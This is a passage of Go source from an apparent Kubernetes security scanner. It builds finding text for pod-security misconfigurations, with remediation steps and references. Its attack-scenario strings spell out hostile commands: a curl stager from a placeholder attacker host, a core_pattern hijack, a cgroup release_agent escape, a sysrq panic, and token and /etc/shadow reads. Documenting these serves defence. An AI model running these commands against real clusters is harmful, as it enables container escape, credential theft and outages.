		Impact: "Variable but always elevated risk: at minimum exposes node-specific files; commonly leaks credentials or enables privilege escalation depending on the path.",
		AttackScenario: []string{
			"Identify the mounted path via `mount` or `cat /proc/mounts` from inside the pod.",
			"Enumerate sensitive contents. For `/etc`: `cat /etc/shadow`, `/etc/kubernetes/admin.conf`. For `/proc`: `echo '|/tmp/x' > /proc/sys/kernel/core_pattern` then trigger a crash.",
			"If writable, drop a payload, modify a config, or symlink-swap.",
			"Confirm impact with `kdigger dig mount` or `deepce.sh -e`.",
			"Persist via the path's owning daemon (cron under `/etc`, systemd unit under `/lib/systemd`, etc.).",
		},
		Remediation: "Replace hostPath with a managed alternative (CSI volume, ConfigMap, Secret, projected volume, or local PV).",
		RemediationSteps: []string{
			"Determine why hostPath is used: config injection, log scraping, GPU device access. Each has a Kubernetes-native replacement.",
			"If hostPath is unavoidable, narrow `path:` to the smallest possible directory, set `type:` to the strictest matching value, and add `readOnly: true` on the volumeMount.",
			"Pair with `runAsNonRoot: true`, drop `ALL` capabilities, and `allowPrivilegeEscalation: false`.",
			fmt.Sprintf("Enforce via PSA `baseline` (denies hostPath) or a Kyverno/Gatekeeper allowlist. Validate: `kubectl get %s/%s -o yaml | grep -A3 hostPath`.", strings.ToLower(kind), name),
		},
		LearnMore: []models.Reference{
			{Title: "Kubernetes — Volumes: hostPath", URL: "https://kubernetes.io/docs/concepts/storage/volumes/#hostpath"},
			refPSS,
			{Title: "Quarkslab — Kubernetes and HostPath", URL: "https://blog.quarkslab.com/kubernetes-and-hostpath-a-love-hate-relationship.html"},
			{Title: "CVE-2021-25741 (subPath/symlink escape)", URL: "https://github.com/kubernetes/kubernetes/issues/104980"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1611, mitreT1552_001, mitreT1083},
	}
}

func contentPodSecAPE001(kind, namespace, name, container string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` allows privilege escalation in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` either omits `securityContext.allowPrivilegeEscalation` or sets it to `true`. This directly controls the `no_new_privs` Linux process flag: when `allowPrivilegeEscalation: false`, the kernel sets `NoNewPrivs: 1` on PID 1 in the container, and any subsequent `execve()` call cannot acquire additional privileges via setuid/setgid binaries, file capabilities, or LSM transitions.\n\n"+
			"Leaving the field unset is dangerous because the runtime default is `true` for backward compatibility. If the container image happens to contain a setuid binary (even an inadvertent one from the base image, like `mount`, `ping`, `su`, or vendor agent helpers), an attacker who lands as a non-root user inside the container can re-acquire root just by exec'ing it.\n\n"+
			"The Pod Security Standards Restricted profile mandates `allowPrivilegeEscalation: false` precisely because it is the gate that makes capability drops and runAsNonRoot meaningful.",
			container, kind, namespace, name),
		Impact: "If an attacker lands as a non-root user, they can re-acquire root via setuid binaries; defeats capability drops and runAsNonRoot defenses.",
		AttackScenario: []string{
			"Gain code execution as a non-root user (web RCE in a Node/Python/Java app).",
			"Enumerate setuid binaries: `find / -perm -4000 -type f 2>/dev/null` (often returns `/usr/bin/passwd`, `/bin/su`, `/bin/mount`, `/usr/bin/newuidmap`).",
			"Exploit one: `su -` if password-less, or a known setuid CVE.",
			"Once root in-container, restore previously-dropped capabilities via setcap-style techniques or chain with another finding.",
		},
		Remediation: "Set `allowPrivilegeEscalation: false` on every container.",
		RemediationSteps: []string{
			"Add `allowPrivilegeEscalation: false` to each container's `securityContext`. Pair with `capabilities.drop: [ALL]` and `runAsNonRoot: true`.",
			"Build/pull images that don't contain setuid binaries; alternatively strip setuid bits in Dockerfile (`find / -perm -4000 -exec chmod u-s {} +`).",
			"Apply Pod Security Admission `restricted` to the namespace.",
			fmt.Sprintf("Validate: `kubectl get pod -n %s -l <selector> -o jsonpath='{.items[*].spec.containers[*].securityContext.allowPrivilegeEscalation}'` returns `false` for every container.", namespace),
		},
		LearnMore: []models.Reference{refPSS,
			{Title: "Christophe Tafani-Dereeper — Stop worrying about allowPrivilegeEscalation", URL: "https://blog.christophetd.fr/stop-worrying-about-allowprivilegeescalation/"},
			{Title: "kernel.org — prctl(PR_SET_NO_NEW_PRIVS)", URL: "https://www.kernel.org/doc/html/latest/userspace-api/no_new_privs.html"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1548_001, mitreT1611},
	}
}

func contentPodSecRoot001(kind, namespace, name, container string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` runs as root (UID 0) in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` runs as UID 0, either via an explicit `runAsUser: 0`, an explicit `runAsNonRoot: false`, or by relying on the image's default user (which for most public images is root). Container UID 0 is mapped to host UID 0 by default (Linux user namespaces are still off-by-default in Kubernetes), so any kernel exploit, capability misuse, or volume-write vulnerability lands with full root privileges.\n\n"+
			"Running as root erodes every layer of in-container defense. A read-only root filesystem can be remounted (`mount -o remount,rw`) if CAP_SYS_ADMIN is held; a kernel CVE that requires root credentials in user-space (the runC \"Leaky Vessels\" CVE-2024-21626 class, the cgroup-release-agent CVE-2022-0492 class) becomes trivially exploitable; and bind-mounted directories owned by host root become writable.\n\n"+
			"The Pod Security Standards Restricted profile requires `runAsNonRoot: true` AND a `runAsUser` ≥ 1.",
			container, kind, namespace, name),
		Impact: "All other in-pod hardening (read-only root, capability drops, seccomp) becomes one CVE away from full host compromise; container-CVE exploit reliability rises dramatically.",
		AttackScenario: []string{
			"Gain code execution as root inside the container.",
			"Read all bind-mounted host files writable to root, including ConfigMaps and Secrets.",
			"Attempt a capability-bearing kernel exploit. For example, trigger CVE-2024-21626 (Leaky Vessels) by spawning a child with `WORKDIR=/proc/self/fd/8` semantics.",
			"With CAP_SYS_ADMIN remount the root filesystem read-write and modify init scripts.",
			"Persist via dropped binaries in `/usr/local/bin` whose mounts may survive container restart.",
		},
		Remediation: "Run as a non-root UID (`runAsUser: 10001`, `runAsNonRoot: true`) and bake a non-root USER into the image.",
		RemediationSteps: []string{
			"In the Dockerfile, add `RUN groupadd -g 10001 app && useradd -u 10001 -g app -s /usr/sbin/nologin app` and `USER 10001`. Verify the binary works (file permissions, port binding < 1024 needs `NET_BIND_SERVICE`).",
			"In the PodSpec, set `securityContext.runAsNonRoot: true`, `runAsUser: 10001`, `runAsGroup: 10001`, `fsGroup: 10001`.",
			"Pair with `allowPrivilegeEscalation: false`, `capabilities.drop: [ALL]`, `readOnlyRootFilesystem: true`, `seccompProfile.type: RuntimeDefault`.",
			fmt.Sprintf("Validate: `kubectl exec <pod> -- id` returns `uid=10001`; `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.runAsUser}'` returns 10001.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refSecurityContext, refNSAHardening,
			{Title: "CVE-2024-21626 (Leaky Vessels)", URL: "https://nvd.nist.gov/vuln/detail/cve-2024-21626"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1611, mitreT1068, mitreT1548_001},
	}
}

func contentSADefault001(kind, namespace, name, serviceAccount string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Workload `%s/%s/%s` runs as the namespace `default` ServiceAccount", kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Workload `%s/%s/%s` does not specify `serviceAccountName` and therefore runs as the namespace's `default` ServiceAccount, which by default has its token auto-mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token`.\n\n"+
			"The `default` SA is harmless in a fresh namespace, but it is a magnet for permission accumulation: operators, Helm charts, and ClusterRoleBindings frequently bind permissions to it (often by mistake, via `subjects: [{kind: ServiceAccount, name: default, namespace: foo}]`), and the only way to know if the SA is dangerous is to enumerate every binding referencing it.\n\n"+
			"The Kubernetes RBAC Good Practices guide explicitly recommends per-workload ServiceAccounts so that the blast radius of an exposed token is bounded by a single workload's needs. An attacker with RCE in this pod reads the token, then runs `kubectl auth can-i --list` to find every accreted permission, often elevated by drift over the namespace's lifetime.",
			kind, namespace, name),
		Impact: "Token theft yields whatever permissions the namespace `default` SA has been granted (often elevated by drift); enables lateral movement to other workloads in the namespace.",
		AttackScenario: []string{
			"RCE in the pod.",
			"Read the SA token: `cat /var/run/secrets/kubernetes.io/serviceaccount/token`.",
			"Enumerate permissions: `kubectl --token=$TOKEN auth can-i --list`.",
			"Exploit any usable verb. Common findings: `secrets/get` (loot all secrets), `pods/exec` (shell into other pods), `pods/create` with privileged template (escalate to node).",
			"Persist by creating a hidden Deployment with the same compromised SA.",
		},
		Remediation: "Create a dedicated ServiceAccount per workload with least-privilege RBAC; disable automount on the namespace `default` SA.",
		RemediationSteps: []string{
			fmt.Sprintf("Create a ServiceAccount: `kubectl -n %s create sa %s-sa`. Grant only the verbs/resources the app actually needs via a Role + RoleBinding.", namespace, name),
			fmt.Sprintf("Reference the new SA in the PodSpec via `serviceAccountName: %s-sa`. If the app does NOT need to talk to the API at all, also set `automountServiceAccountToken: false`.", name),
			fmt.Sprintf("Disable automount on the namespace default SA: `kubectl patch sa default -n %s -p '{\"automountServiceAccountToken\": false}'`.", namespace),
			fmt.Sprintf("Validate: `kubectl get pod -n %s -l <selector> -o jsonpath='{.items[*].spec.serviceAccountName}'` returns the new SA, not `%s`.", namespace, serviceAccount),
		},
		LearnMore: []models.Reference{
			{Title: "Kubernetes — Configure Service Accounts for Pods", URL: "https://kubernetes.io/docs/tasks/configure-pod-container/configure-service-account/"},
			{Title: "Kubernetes — Service Accounts", URL: "https://kubernetes.io/docs/concepts/security/service-accounts/"},
			{Title: "Kubernetes — RBAC Good Practices", URL: "https://kubernetes.io/docs/concepts/security/rbac-good-practices/"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1552_001, mitreT1078, mitreT1528},
	}
}

func contentPodSecReadonly001(kind, namespace, name, container string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` has a writable root filesystem in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` either omits `securityContext.readOnlyRootFilesystem` or sets it to `false`. The container's root filesystem is therefore writable: any process inside the container can drop new binaries to `/usr/local/bin`, modify in-image executables, plant a webshell under a static-served path, or rewrite configuration files that the application reads on the next request.\n\n"+
			"A writable rootfs converts a transient code-execution bug into something durable. Cryptominer droppers (xmrig, kinsing), web-shells, opportunistic supply-chain payloads, and credential-stealing libpreload tricks all assume they can `chmod +x` something they wrote. Flipping the rootfs to read-only neutralises that step: every `write(2)` outside an explicitly-mounted volume returns `EROFS`, and the attacker has to escalate to a kernel CVE just to land a binary. The Pod Security Standards Restricted level requires `readOnlyRootFilesystem: true` for this reason.\n\n"+
			"Legitimate writes (caches, scratch space, runtime sockets, the JVM `/tmp` directory) belong in explicit `emptyDir` volumes mounted at known paths. That keeps the writable surface small, scoped to the workload's actual needs, and out of reach of process injection that targets shared in-image paths.",
			container, kind, namespace, name),
		Impact: "Converts a single RCE into long-lived persistence inside the container; dropper-based malware, webshells, and binary tampering all become trivial.",
		AttackScenario: []string{
			"Gain code execution inside the container (web RCE, deserialisation gadget, vulnerable dependency).",
			"Probe writability: `touch /usr/local/bin/x && echo writable` — succeeds because rootfs is mutable.",
			"Drop a stager: `curl -sSL http://attacker/x -o /usr/local/bin/sysd && chmod +x /usr/local/bin/sysd && /usr/local/bin/sysd &`.",
			"Plant a backdoor in the application: rewrite `node_modules/.bin/`, `site-packages/...`, or `/etc/ld.so.preload` so the next request loads attacker code.",
			"Survive container restart by writing to any in-image path that the deployment treats as immutable (config files re-read on boot, init scripts).",
		},
		Remediation: "Set `readOnlyRootFilesystem: true` on every container; mount `emptyDir` volumes for legitimate writable paths.",
		RemediationSteps: []string{
			"Identify the directories the workload actually writes to (`/tmp`, `/var/run`, `/var/cache/<app>`, JVM temp). Add an `emptyDir` volume and `volumeMount` for each.",
			"Set `securityContext.readOnlyRootFilesystem: true` on each container. Pair with `allowPrivilegeEscalation: false`, `capabilities.drop: [ALL]`, `runAsNonRoot: true`.",
			"Apply Pod Security Admission `restricted` to the namespace so future regressions are blocked at admit time.",
			fmt.Sprintf("Validate: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.readOnlyRootFilesystem}'` returns `true` for every container.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refSecurityContext, refNSAHardening,
			{Title: "Snyk — 10 Kubernetes security context settings you should understand", URL: "https://snyk.io/blog/10-kubernetes-security-context-settings-you-should-understand/"},
			{Title: "Aqua — Container persistence techniques", URL: "https://www.aquasec.com/cloud-native-academy/container-security/container-persistence/"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1611, mitreT1554, mitreT1543},
	}
}

func contentPodSecSeccomp001(kind, namespace, name, container string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` runs without a seccomp profile in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` either omits `securityContext.seccompProfile` (at both container and pod level) or sets it to `Unconfined`. The container therefore inherits the host kernel's unfiltered syscall surface — roughly 340 syscalls on a modern x86_64 Linux. The runtime's default seccomp profile (`RuntimeDefault`) blocks about 44 of those, including the syscall families that container-escape exploits depend on.\n\n"+
			"Why that matters in practice: most container-escape CVEs published in the last five years were either fully blocked or substantially harder to weaponise under `RuntimeDefault`. CVE-2022-0492 (cgroup release_agent escape) needs `unshare(CLONE_NEWUSER|CLONE_NEWNS)` and `mount` — both filtered. CVE-2024-21626 \"Leaky Vessels\" abuses runc's working-directory handling at process start; default seccomp doesn't fully neutralise it but blocks several reliable post-exploitation primitives. Dirty Pipe (CVE-2022-0847), CVE-2022-0185 fsconfig, and the user-namespace + io_uring chain (CVE-2022-32250 family) all hit syscalls the default profile denies (`keyctl`, `add_key`, `bpf`, `userfaultfd`, `clone3` with namespace flags).\n\n"+
			"The Pod Security Standards Restricted level mandates `seccompProfile.type: RuntimeDefault` or `Localhost` (with a pinned profile name). `Unconfined` is explicit opt-out and is forbidden. Container-level overrides take precedence; if absent, the pod-level setting applies. With nothing set at either level, the kernel runs the container without a seccomp filter at all.",
			container, kind, namespace, name),
		Impact: "Restores the full Linux syscall surface to in-container code; every recent container-escape exploit becomes substantially more reliable.",
		AttackScenario: []string{
			"Gain code execution inside the container.",
			"Check the seccomp state: `grep Seccomp /proc/1/status` returns `0` (disabled) or `Unconfined`. Under `RuntimeDefault` it would return `2` (filtered).",
			"Stage a cgroup release_agent escape (CVE-2022-0492 class): `unshare -UrmC --propagation=unchanged` to spawn a user-namespaced shell, then `mount -t cgroup -o rdma cgroup /mnt/c && echo 1 > /mnt/c/notify_on_release && echo '#!/bin/sh\\nbash -c \"...\" > /tmp/x' > /mnt/c/release_agent`.",
			"Trigger the release: write a PID to `cgroup.procs` and exit. The kernel runs the release_agent payload on the host as root.",
			"Under `RuntimeDefault` the same chain fails at step 3 because `unshare` returns `EPERM`; the escape cannot start.",
		},
		Remediation: "Set `securityContext.seccompProfile.type: RuntimeDefault` on every container (or once at the pod level).",
		RemediationSteps: []string{
			"Add `seccompProfile: { type: RuntimeDefault }` to either each container's `securityContext` or the pod-level `securityContext` (container-level wins on conflict).",
			"For workloads that need a non-default filter (eBPF tooling, debuggers), ship a custom profile under `/var/lib/kubelet/seccomp/profiles/` on each node and set `type: Localhost` with `localhostProfile: <path>`. Never use `Unconfined`.",
			"Apply Pod Security Admission `restricted` to the namespace to lock the requirement in at admit time.",
			fmt.Sprintf("Validate: `kubectl exec -n %s <pod> -- grep Seccomp /proc/1/status` returns `2`. Inspect spec: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.seccompProfile.type}'`.", namespace, strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refNSAHardening, refSecurityContext,
			{Title: "Kubernetes — Restrict a Container's Syscalls with seccomp", URL: "https://kubernetes.io/docs/tutorials/security/seccomp/"},
			{Title: "Docker — Seccomp security profiles", URL: "https://docs.docker.com/engine/security/seccomp/"},
			{Title: "CVE-2022-0492 — cgroup release_agent container escape", URL: "https://nvd.nist.gov/vuln/detail/CVE-2022-0492"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1611, mitreT1068, mitreT1548_001},
	}
}

func contentPodSecProcmount001(kind, namespace, name, container string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` requests Unmasked /proc in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` sets `securityContext.procMount: Unmasked`. This is an explicit opt-in — the default value `Default` is safe — and it disables the runtime's normal masking of `/proc`. Under `Default`, runc bind-mounts a small set of sensitive `/proc` paths to `/dev/null` (`maskedPaths`) and remounts another set read-only (`readonlyPaths`): `/proc/kcore`, `/proc/keys`, `/proc/latency_stats`, `/proc/timer_list`, `/proc/sched_debug`, `/proc/sysrq-trigger`, `/proc/sys/kernel/core_pattern`, `/proc/asound`, `/proc/bus`, `/proc/fs`, `/proc/irq`. Setting `Unmasked` strips that protection and exposes every path to the container as the kernel sees them.\n\n"+
			"The unmasked surface is directly weaponisable from the container, even without extra capabilities in some cases. `/proc/sysrq-trigger` accepts a single character that drives the kernel's SysRq handler — `echo c > /proc/sysrq-trigger` panics the host (DoS). `/proc/sys/kernel/core_pattern` controls what userspace handler the kernel runs on a coredump; writing `|/tmp/x` and then triggering a crash in *any* process on the node causes the kernel to execute the named binary as root on the host (`CVE-style escape primitive`, no exploit chain required). `/proc/kcore` exposes kernel memory directly to readers with the right capability, enabling credential extraction.\n\n"+
			"Pod Security Standards forbid non-Default `procMount` below the Privileged level — both Baseline and Restricted block it at admit time. There is essentially no legitimate application use case for `Unmasked`; it exists for narrow nested-container research scenarios.",
			container, kind, namespace, name),
		Impact: "Direct host kernel surface from the container: kernel panic, root command execution via core_pattern, kernel memory disclosure via /proc/kcore.",
		AttackScenario: []string{
			"Gain code execution inside the container with `procMount: Unmasked`.",
			"Confirm: `ls -la /proc/sysrq-trigger /proc/kcore` — both visible as real device-like files instead of `/dev/null` symlinks.",
			"Stage core_pattern hijack: `echo '|/tmp/payload' > /proc/sys/kernel/core_pattern && cp $(which evil) /tmp/payload && chmod +x /tmp/payload`.",
			"Trigger a coredump in any process on the node (`kill -SIGSEGV $$` inside the container suffices on most kernels). The kernel executes `/tmp/payload` as root on the host on the next coredump.",
			"Alternatively, panic the node for denial-of-service: `echo c > /proc/sysrq-trigger`.",
		},
		Remediation: "Remove `procMount: Unmasked` from the container `securityContext` (the default `Default` is the safe value).",
		RemediationSteps: []string{
			"Audit why `procMount: Unmasked` was set; the only legitimate uses are nested-container research scenarios. Drop the field for ordinary workloads.",
			"Apply Pod Security Admission `baseline` (or stricter) to the namespace: `kubectl label ns <ns> pod-security.kubernetes.io/enforce=baseline`. Baseline forbids non-Default `procMount`.",
			"For nested-container needs, run the workload in an isolated cluster or use a virtualisation-based runtime (Kata, gVisor) rather than relaxing host /proc masking.",
			fmt.Sprintf("Validate: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.procMount}'` is empty.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refPSA, refSecurityContext, refNSAHardening,
			{Title: "OCI runtime-spec — Linux configuration (maskedPaths / readonlyPaths)", URL: "https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md"},
			{Title: "Trail of Bits — Understanding Docker container escapes", URL: "https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/"},
			{Title: "Kubernetes KEP — ProcMountType", URL: "https://github.com/kubernetes/enhancements/tree/master/keps/sig-node/2887-procmount-type"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1611, mitreT1068, mitreT1083},
	}
}

// contentPodSecCgroup001 builds the enriched content for KUBE-PODSEC-CGROUP-001:
// a non-privileged container that asks for a writable cgroup filesystem through
// securityContext.cgroupOptions.mountMode (KEP-5474, alpha in Kubernetes 1.38).
func contentPodSecCgroup001(kind, namespace, name, container, mode string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` requests a writable cgroup filesystem in `%s/%s/%s`", container, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` sets `securityContext.cgroupOptions.mountMode: %s`. The field comes from KEP-5474 and is alpha in Kubernetes 1.38 behind the `CgroupOptions` feature gate on kube-apiserver and kubelet (off by default). With `ReadWrite`, the container runtime mounts `/sys/fs/cgroup` read-write for the container's own cgroup subtree, so the container can create sub-cgroups and enable controllers for them. Before this field, a writable cgroup filesystem needed `privileged: true` (which most admission policies reject) or a runtime-wide setting on the node; this field grants it per container, without `privileged`.\n\n"+
			"The kernel confines the writes: the feature is cgroup v2 only, the host must mount cgroup2 with `nsdelegate`, and the container runs in its own cgroup namespace, so it cannot raise its own limits or touch other pods' cgroups. The cgroup v1 `release_agent` escape (CVE-2022-0492) does not apply. What remains is a larger node attack surface reachable from an unprivileged pod: every cgroupfs write handler in the node kernel, and node-level resources that the container's own `memory.max` does not count. In the KEP's own test, one container held to a 128Mi memory limit created about 42,000 sibling cgroups and pushed a node to `NotReady` (slab memory and inotify watches ran out). The kubelet now caps live descendants and depth on the Pod cgroup when this mode is in use, so that DoS depends on the kubelet, the runtime and the node configuration all doing their part.\n\n"+
			"Pod Security Standards **Restricted** forbids any `mountMode` other than unset or `ReadOnly`. **Baseline** and **Privileged** allow it, so a namespace that enforces only `baseline` admits this pod. Custom admission rules (Kyverno, Gatekeeper, ValidatingAdmissionPolicy) written before 1.38 that look only for `privileged: true` do not know the field and admit it too.",
			container, kind, namespace, name, mode),
		Impact: "Unprivileged pod gains write access to its cgroup v2 subtree: wider node-kernel attack surface and a node resource-exhaustion path that the container's own limits do not bound.",
		AttackScenario: []string{
			fmt.Sprintf("Gain code execution inside container `%s` (any user who can create pods in the namespace can also just set the field on a new pod, if admission allows it).", container),
			"Confirm the mount is writable: `grep cgroup2 /proc/self/mounts` shows `rw`, and `mkdir /sys/fs/cgroup/probe` succeeds.",
			"Create sub-cgroups in a loop (`for i in $(seq 1 100000); do mkdir /sys/fs/cgroup/c$i || break; done`). Where the kubelet's descendant limit is missing, this grows node slab memory and inotify watches until the node goes `NotReady`, taking every pod on it down.",
			"Use the writable cgroupfs as kernel attack surface: write handlers that were reachable only from privileged containers are now reachable from this one.",
		},
		Remediation: "Remove `securityContext.cgroupOptions` (or set `mountMode: ReadOnly`) unless the workload needs to manage its own sub-cgroups; enforce PSA `restricted`, which rejects `ReadWrite`.",
		RemediationSteps: []string{
			"Check why the field is set. The KEP's use cases are nested containers (Docker-in-Docker), per-worker sub-cgroups (Ray) and VM pods (KubeVirt). Drop it for anything else.",
			"Removing the field leaves the runtime default, which is read-only unless the node's runtime is configured to make cgroups writable by default (for example containerd's `cgroup_writable` setting). Setting `mountMode: ReadOnly` overrides that default, but then the pod schedules only to nodes that declare the `CgroupOptions` feature.",
			"Enforce Pod Security Admission `restricted` on the namespace: `kubectl label ns <ns> pod-security.kubernetes.io/enforce=restricted`. `baseline` does not block this field.",
			"Update custom admission rules that reject `privileged: true` so they also reject `cgroupOptions.mountMode` other than `ReadOnly` in containers and init containers.",
			"Where the field must stay, keep the `CgroupOptions` gate off on clusters that do not need it, and confirm nodes mount cgroup2 with `nsdelegate` and the kubelet sets the Pod cgroup's `cgroup.max.descendants` and `cgroup.max.depth`.",
			fmt.Sprintf("Validate: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.cgroupOptions.mountMode}'` is empty or `ReadOnly`.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refPSA, refSecurityContext,
			{Title: "Kubernetes KEP-5474 — Enable writable cgroups for unprivileged containers", URL: "https://github.com/kubernetes/enhancements/tree/master/keps/sig-node/5474-enable-writable-cgroups"},
			{Title: "Linux kernel — Control Group v2 (delegation and nsdelegate)", URL: "https://docs.kernel.org/admin-guide/cgroup-v2.html"},
		},
		MitreTechniques: []models.MitreTechnique{mitreT1499, mitreT1068},
	}
}

// contentPodSecCaps001 builds the enriched content for KUBE-PODSEC-CAPS-001, the dangerous
// Linux-capability rule. The per-capability justification lookup in dangerousCapabilities
// drives both the per-finding description prefix and the choice of MITRE technique citations.
func contentPodSecCaps001(kind, namespace, name, container, capName string) ruleContent {
	scope := scopeForWorkload(kind, namespace, name)
	risk, ok := dangerousCapabilities[capName]
	reason := "grants a kernel privilege a typical workload does not need"
	if ok {
		reason = risk.Reason
	}
	return ruleContent{
		Title: fmt.Sprintf("Container `%s` adds dangerous capability `CAP_%s` in `%s/%s/%s`", container, capName, kind, namespace, name),
		Scope: scope,
		Description: fmt.Sprintf("Container `%s` in `%s/%s/%s` requests `capabilities.add: [%s]` (or `[ALL]`, which is equivalent). `CAP_%s` %s. Linux capabilities split root's powers into roughly 40 buckets; the principle is to drop every capability and add back only the narrow ones the workload actually needs (most apps need none, or only `CAP_NET_BIND_SERVICE` for ports < 1024).\n\n"+
			"Pod Security Standards Baseline forbids every capability on the dangerous-capability allow-list except `NET_BIND_SERVICE`; Restricted further requires `capabilities.drop: [ALL]` and limits `add` to `NET_BIND_SERVICE`. Adding `SYS_ADMIN`, `SYS_MODULE`, `SYS_RAWIO`, `BPF`, or `NET_ADMIN` is functionally equivalent to `privileged: true` for the relevant attack surface; the remaining caps on the list each unlock a specific class of escape or credential-theft primitive (ptrace memory-read, DAC bypass, mknod-based host-disk read, raw-socket sniffing, chroot escape, audit-log forgery).\n\n"+
			"This finding is per (container, capability): a container that adds three dangerous caps emits three findings so reports can rank fixes individually.",
			container, kind, namespace, name, capName, capName, reason),
		Impact: fmt.Sprintf("CAP_%s in a container removes a defense layer the Pod Security Standards rely on; depending on the capability, this enables direct host takeover (SYS_MODULE, SYS_RAWIO, MKNOD), credential theft (SYS_PTRACE, DAC_OVERRIDE), or sustained lateral movement (NET_ADMIN, NET_RAW, BPF).", capName),
		AttackScenario: []string{
			fmt.Sprintf("Attacker gains code execution inside container `%s`.", container),
			fmt.Sprintf("They confirm the capability is held: `capsh --print | grep %s` or `grep Cap /proc/1/status` decoded with `capsh --decode=<hex>`.", capName),
			capabilityAttackerStep(capName),
			"They pivot from the in-container primitive: write to the host filesystem, exfiltrate kubelet credentials, or sniff service-mesh traffic depending on the capability.",
			"Public tooling automates several of these (`amicontained`, `kdigger dig capabilities`, `deepce.sh`).",
		},
		Remediation: fmt.Sprintf("Remove `CAP_%s` from `capabilities.add`. If the workload truly needs it, scope the requirement and document the threat model.", capName),
		RemediationSteps: []string{
			fmt.Sprintf("Audit why the container requests `CAP_%s`. Capability requirements should appear in the application's deployment notes; if no one can justify it, drop it.", capName),
			"Set `securityContext.capabilities.drop: [ALL]` on the container. Add back only the specific capabilities required (most workloads need none; web servers binding < 1024 need `NET_BIND_SERVICE`). Never use `capabilities.add: [ALL]`.",
			"Apply Pod Security Admission `baseline` (or `restricted`) to the namespace so future capability regressions are blocked at admit time: `kubectl label ns " + namespace + " pod-security.kubernetes.io/enforce=baseline`.",
			fmt.Sprintf("Validate: `kubectl get %s/%s -n %s -o jsonpath='{.spec.template.spec.containers[*].securityContext.capabilities}'` should show only `drop: [ALL]` plus a tiny `add` list.", strings.ToLower(kind), name, namespace),
		},
		LearnMore: []models.Reference{refPSS, refPSA, refSecurityContext, refNSAHardening,
			{Title: "Linux man-pages — capabilities(7)", URL: "https://man7.org/linux/man-pages/man7/capabilities.7.html"},
			{Title: "Aqua Security — Container Escape via Linux Capabilities", URL: "https://blog.aquasec.com/container-security-deep-dive-into-securing-linux-namespaces"},
		},
		MitreTechniques: capabilityMitreTechniques(capName),
	}
}

// capabilityAttackerStep returns a one-line, capability-specific exploit primitive
// for the attacker walkthrough. Falls back to a generic message for capabilities
// the table does not enumerate (defensive: dangerousCapabilities and this map should
// stay in sync).
func capabilityAttackerStep(capName string) string {
	switch capName {
	case "SYS_ADMIN":
		return "They use `unshare(CLONE_NEWNS)` and `mount` to mount the host root filesystem, or load an eBPF program via `bpf()`; CVE-2022-0492 (cgroup release_agent) is one of many SYS_ADMIN-only escapes."
	case "SYS_MODULE":
		return "They craft a malicious kernel module (`gen_module.sh`-style toolkit) and load it with `init_module()`; the module runs in ring 0 on the host."
	case "SYS_RAWIO":
		return "They open `/dev/mem` and read kernel-resident credentials, or `iopl()` to talk to host hardware directly."
	case "NET_ADMIN":
		return "They install iptables NAT rules redirecting other pods' service traffic through their own listener, or create a tunnel interface to exfiltrate data past egress controls."
	case "BPF":
		return "They load an eBPF program attached to `sys_enter` (kprobe), logging every syscall argument including credentials passed to `execve`."
	case "SYS_PTRACE":
		return "They ptrace another container's process (under `hostPID`, any host process) and read `/proc/<pid>/mem` to extract ServiceAccount tokens, secrets, or in-memory cryptographic keys."
	case "DAC_OVERRIDE":
		return "They read `/etc/shadow` inside the container, or sensitive hostPath mounts whose mode bits would otherwise deny the container's UID."
	case "MKNOD":
		return "They `mknod /dev/sda1 b 8 1` (recreating the host block device) and read the host filesystem block-by-block."
	case "SYS_CHROOT":
		return "They `chroot` out of a pivoted rootfs sandbox (combined with a writeable rootfs and a SUID binary, this is a sandbox-escape primitive)."
	case "NET_RAW":
